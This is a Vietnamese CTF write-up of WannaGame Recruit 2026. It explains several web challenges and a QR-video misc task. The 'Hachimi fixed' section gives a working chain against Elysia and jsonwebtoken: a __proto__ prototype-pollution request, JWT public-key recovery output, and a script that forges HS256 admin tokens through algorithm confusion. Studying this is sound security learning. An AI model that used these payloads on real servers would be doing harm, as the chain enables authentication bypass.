---
title: WannaGame Recruit 2026
categories: [CTF Writeup]
tags: [CTF]

---

Mình vừa tham gia giải WannaGame Recruit 2026, mình có giải được 3 bài, trong đó có 2 bài web và 1 bài misc(**Hachimi, Hachimi revenge, README**). Khi kết thúc giải thì mình cũng có giải thêm 2 bài web(**Hachimi fixed, Hachimi revenge fixed**).

# **Hachimi**
![Screenshot 2026-09-13 at 06.59.17](/assets/img/wannagame-recruit-2026/01_By7_wDQYfl.png)

Sau khi đọc sơ qua source code trong file  `app/src/routes/admin.tsx` thì challenge này thì nếu mình đăng nhập được vào trang `admin` thì sẽ trả ra cho mình flag.
Để vào được vào được trang admin thì mình phải vượt qua được hàm `verifyToken`
![image](/assets/img/wannagame-recruit-2026/02_SJPdoP7tzg.png)


Lúc đầu khi check qua source code thì mình trong folder `secrets` có để 2 file là key(private key) và key.pub(public key), thì mình nghĩ là key này là key thật trên server nên mình mới viết 1 script để sign token, vì server sẽ parse cookie, gọi verifyToken(token), giải mã JWT payload và lấy trường payload.username.

`signToken.tsx` dùng lệnh `npx tsx signToken.tsx` để chạy
``` tsx
import sshpk from "sshpk";
import jwt from "jsonwebtoken";

const privateRaw = `-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAaAAAABNlY2RzYS
1zaGEyLW5pc3RwMjU2AAAACG5pc3RwMjU2AAAAQQRxZW5BYdz6aciDNHwI85VigognCLsb
8DmZig6xSIMk/HxGvl8mbSa1HQpKdXMyr80OGjvttPv7cRy1DF2qwJMSAAAAsKnr9Xup6/
V7AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBHFlbkFh3PppyIM0
fAjzlWKCiCcIuxvwOZmKDrFIgyT8fEa+XyZtJrUdCkp1czKvzQ4aO+20+/txHLUMXarAkx
IAAAAgcSZLPOHCEcUwtcquwTNHUicNSG+Bv+WS3j9P/fdzlzgAAAAVd2lua3lAREVTS1RP
UC1COVBUUEpVAQID
-----END OPENSSH PRIVATE KEY-----`;
const publicRaw = `ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBHFlbkFh3PppyIM0fAjzlWKCiCcIuxvwOZmKDrFIgyT8fEa+XyZtJrUdCkp1czKvzQ4aO+20+/txHLUMXarAkxI=`;

function parseKey(
  type: "private" | "public",
  key: string,
  options: { format?: "pem" | "pkcs8" | "ssh" | "openssh" } = {},
): string {
  let parsedKey: sshpk.Key | sshpk.PrivateKey;
  if (type === "private") {
    parsedKey = sshpk.parsePrivateKey(key, "auto");
  } else {
    parsedKey = sshpk.parseKey(key, "auto");
  }
  return parsedKey.toString(options.format || "pem");
}

function signToken(
  payload: object,
  expiresIn: jwt.SignOptions["expiresIn"] = "1h",
) {
  return jwt.sign(payload, parseKey("private", privateRaw), { algorithm: "ES256", expiresIn });
}

function verifyToken<T = object>(token: string) {
  return jwt.verify(token, parseKey("public", publicRaw)) as T;
}


const token = signToken({ sub: "1", username: "admin" });
const payload = verifyToken<{ sub: number; username: string }>(
          String(token),
      );
console.log(token);
console.log(payload.username);
```
cả 3 hàm `parseKey`, `signToken`, `verifyToken` mình đều lấy từ `app/src/utils/key.ts`, mình chỉ sửa lại phân lấy file thành gán biến `const` còn logic thì mình giữ nguyên.

Sau khi test thay cookie(bằng burpsuite) của mình bằng cookie chạy từ script trên thì mình lại không vào được, nó redirect mình về /login. Thì mình mới nghĩ rằng 2 key này chắc là fake, chỉ dùng để chạy docker.

Mình chuyển sang hướng khác, đọc lại source code thì mình mới để ý rằng trong `app/src/utils/data.ts`, ban đầu `const users = new Map<number, User>()` hoàn toàn rỗng và không hề có tài khoản admin -> sẽ chưa có tài khoản admin trên server, đồng thời /register không hề chặn việc đăng ký username "admin" -> khi mình đăng nhập account với tên là admin thì `payload.username` trong token sẽ là admin.
Thì mình tạo tài khoản với username là admin, sau đó đăng nhập vào rồi vào trang /admin
![Screenshot 2026-09-13 at 07.58.36](/assets/img/wannagame-recruit-2026/03_B1Caru7KMg.png)

# **Hachimi Revenge**
![Screenshot 2026-09-13 at 08.01.50](/assets/img/wannagame-recruit-2026/04_HyQELdmFGe.png)
Mới đầu đọc qua thì mình thấy bài này và bài hachimi y chang nhau. Mình vẫn thấy 2 key, đương nhiên mình sẽ không exploit theo cách đấy. nên mình chạy thử lệnh để tìm sự khác biệt giữa 2 bài.
![Screenshot 2026-09-13 at 08.07.40](/assets/img/wannagame-recruit-2026/05_By9_wu7Ffx.png)
> `Object.hasOwn(object, property)`
> * Trả về true: Nếu thuộc tính đó do chính object sở hữu trực tiếp.
> * Trả về false: Nếu thuộc tính không tồn tại, hoặc là thuộc tính kế thừa từ prototype.
[https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Object/hasOwn](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Object/hasOwn)

Điểm khác biệt duy nhất là ở bài Hachimi trước, server chỉ kiểm tra lỏng lẻo `payload.username === "admin"`. Còn ở Hachimi Revenge, server thêm điều kiện Object.hasOwn(payload, 'username') để đảm bảo thuộc tính username phải thuộc về chính đối tượng payload chứ không phải được kế thừa từ prototype

Thì mình nghĩ có check thêm cái này cũng không quan trọng, vì dù có là key thật, sign token xong thì username nó vẫn là thuộc tính trong payload(cách này không exploit được).
Nên mình vẫn làm theo bài ở trên là đăng kí tài khoản với username là admin và đăng nhập vào rồi vào trang /admin
![Screenshot 2026-09-13 at 08.19.14](/assets/img/wannagame-recruit-2026/06_BJfUqO7FMx.png)


Theo mình nghĩ, ở bài này tác giả tưởng rằng ở bài Hachimi, người chơi đã dùng Prototype Pollution để chèn `Object.prototype.username = "admin"` (nếu inject qua prototype thì `Object.hasOwn(payload, 'username')` sẽ trả về `false`). Vì vậy tác giả thêm Object.hasOwn nhằm vá lỗi Prototype Pollution

# **README**
![Screenshot 2026-09-13 at 08.28.46](/assets/img/wannagame-recruit-2026/07_S1wv3d7tGe.png)
[https://www.youtube.com/watch?v=MJXCseh9sns](https://www.youtube.com/watch?v=MJXCseh9sns)
challenge này cho mình 1 cái link yt như trên và kêu mình tìm gì đó. Khi mình bấm vào xem thì được một video với mã QR thay đổi liên tục.
Khi nhìn thấy đó là QR thứ mình nghĩ duy nhất đến chính là scan nó, nhưng mà nó thay đổi quá nhanh, mình có thử pause lại một đoạn để scan thử nhưng không ra gì cả (mình có thử tăng chất lượng video lên rồi nhưng vẫn không được).
Sau đó mình lên gg search 1 số từ khoá như sau: `scan qr code change constantly`, `scan constant loop qr code`, `endless stream of animated QR codes`,...
sau một hồi tìm kiếm thì mình tìm được video khá giống ở trên instagram
[https://www.instagram.com/p/Dbi6JAPDz5o/](https://www.instagram.com/p/Dbi6JAPDz5o/)
thì tác giả có cho mình trang github này:
[https://github.com/bashalarmistalt/decimen-optical-transfer/](https://github.com/bashalarmistalt/decimen-optical-transfer/)
vào đây thì sẽ cho mình thử một trang web: [https://decimen.app/](https://decimen.app/)
sau đó mình dùng điện thoại vào trang web này rồi vào receive để scan.

sau khi scan xong thì mình sẽ nhận được tấm ảnh như sau
![Screenshot 2026-09-13 at 09.10.16-200x430](/assets/img/wannagame-recruit-2026/08_ryatDF7YGg.png)

# **Hachimi fixed**
![Screenshot 2026-09-13 at 22.23.53](/assets/img/wannagame-recruit-2026/09_Hk-meBVFfe.png)

mình có thử chạy lệnh diff để xem thử bài này và bài hachimi ở phía trên có gì khác không
![Screenshot 2026-09-13 at 22.27.07](/assets/img/wannagame-recruit-2026/10_Sy9GWr4YGe.png)
thì mình thấy nó đã thêm tài khoản admin, nên cách tạo tài khoản với username admin sẽ không hoạt động, nên mình sẽ chuyển sang hướng exploit khác.
**shout out to anh winky**, sau một hồi mình ngồi tìm hoài không ra thì a có cho mình hint và hướng để solve bài này(trong lúc giải đang diễn ra).
a winky có test cho mình 2 đoạn code như này
``` js
> a = {'hoang':'ashjdflkjahsdlfkahskfjas'}
{ hoang: 'ashjdflkjahsdlfkahskfjas' }
> b = {}
{}
> typeof b.__proto__
'object'
> a.__proto__.test = 'from prototype'
'from prototype'
> b.test
'from prototype'
```

``` js
> a.__proto__
[Object: null prototype] { test: 'from prototype' }
> b.__proto__
[Object: null prototype] { test: 'from prototype' }
> ''.__proto__.__proto__
[Object: null prototype] { test: 'from prototype' }
> [].__proto__.__proto__
[Object: null prototype] { test: 'from prototype' }
```
[https://portswigger.net/web-security/prototype-pollution/server-side](https://portswigger.net/web-security/prototype-pollution/server-side)
điều này có nghĩa là mọi kiểu dữ liệu trong js đều được kế thừa `[Object: null prototype]` 
nếu các bạn add thêm 1 `.__proto__` thì các bạn sẽ nhận được `null`. Vậy nên mọi kiểu dữ liệu đề được xuất phát từ `null`
`null` -> `[Object: null prototype]` --> `{}` --> `data type`

mình có tìm hiểu search trên gg về cơ chế hoạt động của prototype inheritance, Khi truy cập `payload.username`, nếu payload không có thuộc tính username, engine JS sẽ tự động đi tìm ngược lên `payload.__proto__`.

như vậy, cơ chế Prototype Inheritance cho phép chúng ta can thiệp vào các thuộc tính mặc định của một Object rỗng {} trên server nếu ta pollute được Object.prototype.
bây giờ chúng ta cần tìm một chỗ để có thể áp dụng cái này vào để có thể bypass một cái gì đó.

khi mình `cd app && npm install && npm audit` (a winky gợi ý hihi) thì mình thấy nó hiện ra một dòng thông báo rằng:
``` terminal
# npm audit report

elysia  <=1.4.26
Severity: critical
Elysia affected by arbitrary code injection through cookie config - https://github.com/advisories/GHSA-8vch-m3f4-q8jf
Elysia vulnerable to prototype pollution with multiple standalone schema validation - https://github.com/advisories/GHSA-hxj9-33pp-j2cc
Elysia has a string URL format ReDoS - https://github.com/advisories/GHSA-f45g-68q3-5w8x
Elysia Cookie Value Prototype Pollution - https://github.com/advisories/GHSA-8hq9-phh3-p2wp
fix available via `npm audit fix --force`
Will install elysia@1.4.30, which is outside the stated dependency range
node_modules/elysia

1 critical severity vulnerability
```

trong trang web này có 1 critical severity vulnerability
thì mình có bấm vào link github để xem thử lỗi đó và thấy nó được chấm điểm tận **9.1/10**
[https://github.com/advisories/GHSA-hxj9-33pp-j2cc](https://github.com/advisories/GHSA-hxj9-33pp-j2cc)
[https://github.com/advisories/GHSA-8vch-m3f4-q8jf](https://github.com/advisories/GHSA-8vch-m3f4-q8jf)
theo mình hiểu về mấy lỗ hổng này thì

Khi một trang có guard(có thể hiểu đơn giản là nó giống như  một bộ lọc áp dụng chung cho một nhóm các route nằm sau nó) sử dụng `standalone schema` kết hợp với schema của chính trang đó, hàm `mergeDeep` của Elysia (phiên bản < 1.4.17) sẽ gộp hai kết quả validate mà không lọc bỏ key `__proto__`!

trong trang github đó có sẵn POC cho mình rồi, mình chỉ việc tìm chỗ để inject thôi. Thì mình thấy được file `app/src/routes/dashboard.tsx` khá giống với example code mà người ta đưa ra.
``` js
export function dashboardRoutes(app: Elysia) {
  return app
    .guard({
      schema: "standalone",
      body: object({
        data: any(), // Schema 1 tại guard
      }),
    })
    // ...
    .post(
      "/dashboard/api/characters",
      ({ body }) => { ... },
      { body: sortSchema }, // Schema 2 tại route handler -> Kích hoạt mergeDeep gây ô nhiễm prototype
    )
```




ngoải ra còn phải bypass qua được phần `verifyToken`
![image](/assets/img/wannagame-recruit-2026/11_rJTS1aVKGl.png)
thì a winky cũng có gợi ý mình thử đọc qua cách mà hàm `verify` trong jwt hoạt động (vì hàm `verifyToken` hoạt động dựa vào hàm `verify`).
Thì mình cũng có mò vào `app/node_modules/jsonwebtoken/verify.js` (trước đó các bạn nhớ `cd app` rồi chạy `npm install`)
theo mình nghĩ, để bypass quá khúc này thì mình sẽ dùng đến một kỹ thuật khá phổ biến đó chỉnh là **algorithm confusion** [https://portswigger.net/web-security/jwt/algorithm-confusion
](https://portswigger.net/web-security/jwt/algorithm-confusion)

đọc trong file `verify.js` từ dòng 120-130:
``` js
if (secretOrPublicKey != null && !(secretOrPublicKey instanceof KeyObject)) {
// kiểm tra xem có tồn tại secretOrPublicKey hay không
  try {
    secretOrPublicKey = createPublicKey(secretOrPublicKey);
// lần đầu giả định nó là public key, nếu tạo được thì 
// return không thì chạy xuống catch phía dưới
  } catch (_) {
    try {
      secretOrPublicKey = createSecretKey(typeof secretOrPublicKey === 'string' ? Buffer.from(secretOrPublicKey) : secretOrPublicKey);
// nếu không phải là public key thì nó sẽ chạy xuống đây, giả định nó 
// là private key, nếu không được nữa thì nó sẽ trả vể catch phía dưới
    } catch (_) {
      return done(new JsonWebTokenError('secretOrPublicKey is not valid key material'))
    }
  }
}
```
từ đây thì mình mới nghĩ ra một ý, vì người ta sử dụng try và catch nên mình sẽ tận dụng bằng cách làm cho `createPublicKey` bị lỗi, thư viện sẽ nhảy vào khối catch và coi chuỗi Public Key này như một Secret Key đối xứng (Symmetric Secret Key) của thuật toán HS256. Khi đó, ta có thể dùng chính chuỗi Public Key công khai này làm Secret Key để tự ký token với thuật toán HS256 mà server vẫn xác thực thành công.
Sau khi tìm hiểu thì mình thấy trang web này [https://algoinsight.io/answers/node-crypto-createpublickey](https://algoinsight.io/answers/node-crypto-createpublickey). `createPublicKey` này chỉ hỗ trợ một số định dạng như pem, pkcs8,jwk. Nên chúng ta có thể chọn một format bất kì khác. Mình thấy trong code có gợi ý sẵn một vài cái:
``` js
export function parseKey(
  type: "private" | "public",
  key: string,
  options: { format?: "pem" | "pkcs8" | "ssh" | "openssh" } = {},
): string {
  let parsedKey: sshpk.Key | sshpk.PrivateKey;
  if (type === "private") {
    parsedKey = sshpk.parsePrivateKey(key, "ssh");
  } else {
    parsedKey = sshpk.parseKey(key, "ssh", { filename: "publickey" });
  }
  return parsedKey.toString(options.format || "pem");
}
```
mình sẽ chọn ssh, nhưng vấn đề tiếp theo ở đây là làm sao để thay đổi format của nó, nếu để ý thì khi `verifyToken` trong file `app/src/utils/key.ts` thì tại option arguement thì trong code lại để trống nên nó mặc định sẽ là một {}, nhìn tới cái này thí mình nghĩ ngay tới cái **prototype inheritance** ở phía trên.

workflow của mình sẽ như thế này:
 `{"format":"ssh"}` vào, khi server `verifyToken` thì ở phần format nó sẽ là {}, từ đó nó sẽ truy ngược về cha của nó thì nó sẽ thấy được `{"format":"ssh"}`.
sau đó thì nó sẽ gây ra lỗi ở hàm `createPublicKey` rồi sử dụng `createSecretKey` để tạo secret key giống khi kí.

Tới đây thì gần như đã xong rồi, bây giờ ta chỉ cần sign token mà do mình tự tạo ra với alg: HS256 và username: admin.

tiếp theo chúng ta sẽ đến phần là **public key ở đâu ra?** mình có thử tạo tài khoản rồi lấy token đó verify bằng `key.pub` trong source code nhưng mà không được nên mình có search để tìm hiểu về `how to find public key of server` hoặc là tương tự vậy, thì mình có thấy 1 repo [https://github.com/FlorianPicca/JWT-Key-Recovery](https://github.com/FlorianPicca/JWT-Key-Recovery). Tool này giúp mình có thể recover public key từ 2 signed jwt, sau đó mình có thử dùng thì đúng là nó hoạt động thật

``` terminal
mac@Macs-MacBook-Pro JWT-Key-Recovery % ./recover.py eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOjMsInVzZXJuYW1lIjoiYiIsImlhdCI6MTc4OTQwMDU0NCwiZXhwIjoxNzg5NDA0MTQ0fQ.yocNOTVvLAPH6oU0WsXp5oOW5CRAesnpBsFNGSuQ8ZzYu2hLe9x3eAG7xqg8EYyCTXftTzVFrU5jtncaAc2r4A eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOjIsInVzZXJuYW1lIjoiYSIsImlhdCI6MTc4OTM5OTg2NSwiZXhwIjoxNzg5NDAzNDY1fQ.m8wEn_EcD1LjJ4MyzVpbnNMPcU7QyCvD3U1TfEMmjm8-WLe7WkPobtsuWxYonVkUFw4DxHErwcp8wOdIeTADTQ
Recovering public key for algorithm ES256...
Found 2 public ECDSA keys !
x=51290564398252596471307760705552737418957198860517828042691575529730822317308
y=56211786415907111930898755290419959440764618823939993483441530071751382307602
-----BEGIN PUBLIC KEY-----
MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEcWVuQWHc+mnIgzR8CPOVYoKIJwi7
G/A5mYoOsUiDJPx8Rr5fJm0mtR0KSnVzMq/NDho77bT7+3EctQxdqsCTEg==
-----END PUBLIC KEY-----

x=36908474484243703950564623226892232200284587566828484322117442223949613807546
y=88200067304712072138070237373133265455037224082377528029466810446292015668640
-----BEGIN PUBLIC KEY-----
MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEUZl0zbHIdThXpUVBILJWxjZg/XlK
kXXbCeVPLp3at7rC/3gRYHejjZTveCYF/G0zCTrtY0nm0xhE7cty9UhdoA==
-----END PUBLIC KEY-----
```

tổng hợp lại là các bước làm sẽ như sau:
ể kích hoạt Prototype Pollution, gửi request đến /dashboard/api/characters để pollute `{"format":"ssh"}` vào
```
POST /dashboard/api/characters HTTP/1.1
...

{
    "data":{
        "sort":"name-az",
        "__proto__": {
          "format":"ssh"
        }
    }
}
```
sau đó thì Get /admin rồi paste token mà mình kí vào, mình có làm một script để kí token như sau, các bạn chỉ cần thay 2 cái public key thành 2 cái chạy ra từ jwt-key-recovery
``` js
const sshpk = require("sshpk");
const jwt = require("jsonwebtoken");

const serverPublicKeyPEM_1 = `-----BEGIN PUBLIC KEY-----
MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAET3wxfgkGX+h+DS8ar6MyqoNzct71
Ku6kkeuEQh0F5cfW5iPHOkjtyMtHe1etcgz32C0EWBZV/ef9vdnHAkXmZQ==
-----END PUBLIC KEY-----`;

const serverPublicKeyPEM_2 = `-----BEGIN PUBLIC KEY-----
MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAErUneyBRMHQBRTC9oYt7Ye43H9Kzs
9L5CiG/FuoTdvbzPOebatfVX/LKHyX6wbIiykrmsT1jtae3hl7wSiY4bVg==
-----END PUBLIC KEY-----`;

function pemToSshSecret(pemKey, withComment = true) {
  const key = sshpk.parseKey(pemKey.trim(), "auto");
  if (withComment) {
    key.comment = "publickey";
  }
  return key.toString("ssh");
}

function signAdminToken(secretKey) {
  const payload = {
    sub: 1,
    username: "admin"
  };
  return jwt.sign(payload, secretKey, { algorithm: "HS256" });
}

const secret1 = pemToSshSecret(serverPublicKeyPEM_1, true);
const token1 = signAdminToken(secret1);

const secret2 = pemToSshSecret(serverPublicKeyPEM_2, true);
const token2 = signAdminToken(secret2);

console.log(token1);
console.log(token2);
```

![Screenshot 2026-09-14 at 23.10.37](/assets/img/wannagame-recruit-2026/12_Skohh5SYzx.png)

# **Hachimi revenge fixed**

Cách của bài hachimi fixed cũng có thể làm được với bài hachimi revenge fixed.
vì mình có chaỵ thử lệnh diff ở 2 bài:
``` terminal
diff -ru --color hachimi_fixed/app/src/routes/admin.tsx hachimi_revenge_fixed/app/src/routes/admin.tsx
--- hachimi_fixed/app/src/routes/admin.tsx      2026-09-12 08:34:19
+++ hachimi_revenge_fixed/app/src/routes/admin.tsx      2026-09-10 21:37:58
@@ -13,7 +13,7 @@
   const payload = verifyToken<{ sub: number; username: string }>(
     String(token),
   );
-      if (payload.username === "admin") {
+      if (Object.hasOwn(payload, 'username') && payload.username === "admin") {
     return await (<AdminPage name={payload.username} />);
   }
   return <ForbiddenPage />;
```
thì cái này cũng giống như bài hachimi và hachimi revenge ở trên, mình cũng đã có giải thích ở phía trên luôn rồi.

![Screenshot 2026-09-14 at 23.22.26](/assets/img/wannagame-recruit-2026/13_S1Qf-oHtfl.png)
(hachimi revenge fixed)

**Cảm ơn các bạn vì đã đọc!!!**